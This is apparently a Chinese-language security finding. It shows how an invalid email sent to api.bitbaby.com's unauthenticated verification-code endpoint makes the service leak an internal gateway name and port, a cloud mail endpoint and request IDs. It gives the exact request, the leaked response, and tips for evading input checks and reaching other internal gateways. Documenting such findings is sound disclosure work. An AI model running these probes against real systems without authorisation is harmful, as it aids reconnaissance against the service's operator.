# 非法邮箱触发下游异常原文 → 内部邮件网关 + 云厂商请求元数据

## 前置
- 零登录、零 token、零验证码
- 目标：`POST https://api.bitbaby.com/partners/api/auth/send_verification_code`（HTTP/2）
- 必须直连：平台 MITM/系统代理对该域 TLS 握手 EOF，`curl --noproxy '*'`

## 请求
```
POST /partners/api/auth/send_verification_code HTTP/2
Host: api.bitbaby.com
Content-Type: application/json

{"account":"not-an-email","verificationType":"LoginCodeValidate","messageType":"EMAIL","language":"en_US"}
```

## 回显（下游异常原文被透传）
```
HTTP/1.1 200
{"msg":"500 Internal Server Error on POST request for \"http://email-gateway:8080/send/custom\": \"{\"code\":-1,\"msg\":\"SDKError:\n   StatusCode: 400\n   Code: InvalidToAddress\n   ... HostId:\"dm.ap-southeast-1.aliyuncs.com\" ... RequestId:01A1EE94-AEBF-3BDD-AC04-B0AAE92B661B ...}\"","code":500}
```

泄露点：
- 内部服务名 + 端口：`email-gateway:8080`（容器/K8s 服务名，非公网域名）
- 云厂商邮件服务区域端点：`dm.ap-southeast-1.aliyuncs.com`（阿里云 DirectMail 新加坡）
- 下游请求 RequestId、SDK 错误码（`InvalidToAddress`）

## 判据 / 对照
- 合法格式邮箱（如 `zz_probe_<rand>@example.com`）→ `200 {"code":200,"msg":null,"data":null}`，**不触发**该报错
- 因此是下游网关异常透传，而不是统一 WAF/错误页 → 定性成立
- 注意 HTTP 状态码是 200，业务码 500；不要只看 status line

## 失败常见原因
- 前端/网关先做邮箱格式正则拦截 → 换其它非法形态（`a@`、`a@b`、超长串），或试 `messageType=SMS` 走短信网关（可能泄另一路内部地址）
- 服务端已关闭异常透传 → 只看 code=500 无 msg 详情，说明已修
- 走代理拿到 MITM 伪造响应 → 改直连复测
- 该站点为国内+海外双栈，注意 dm 区域端点差异（ap-southeast-1 vs cn-hangzhou）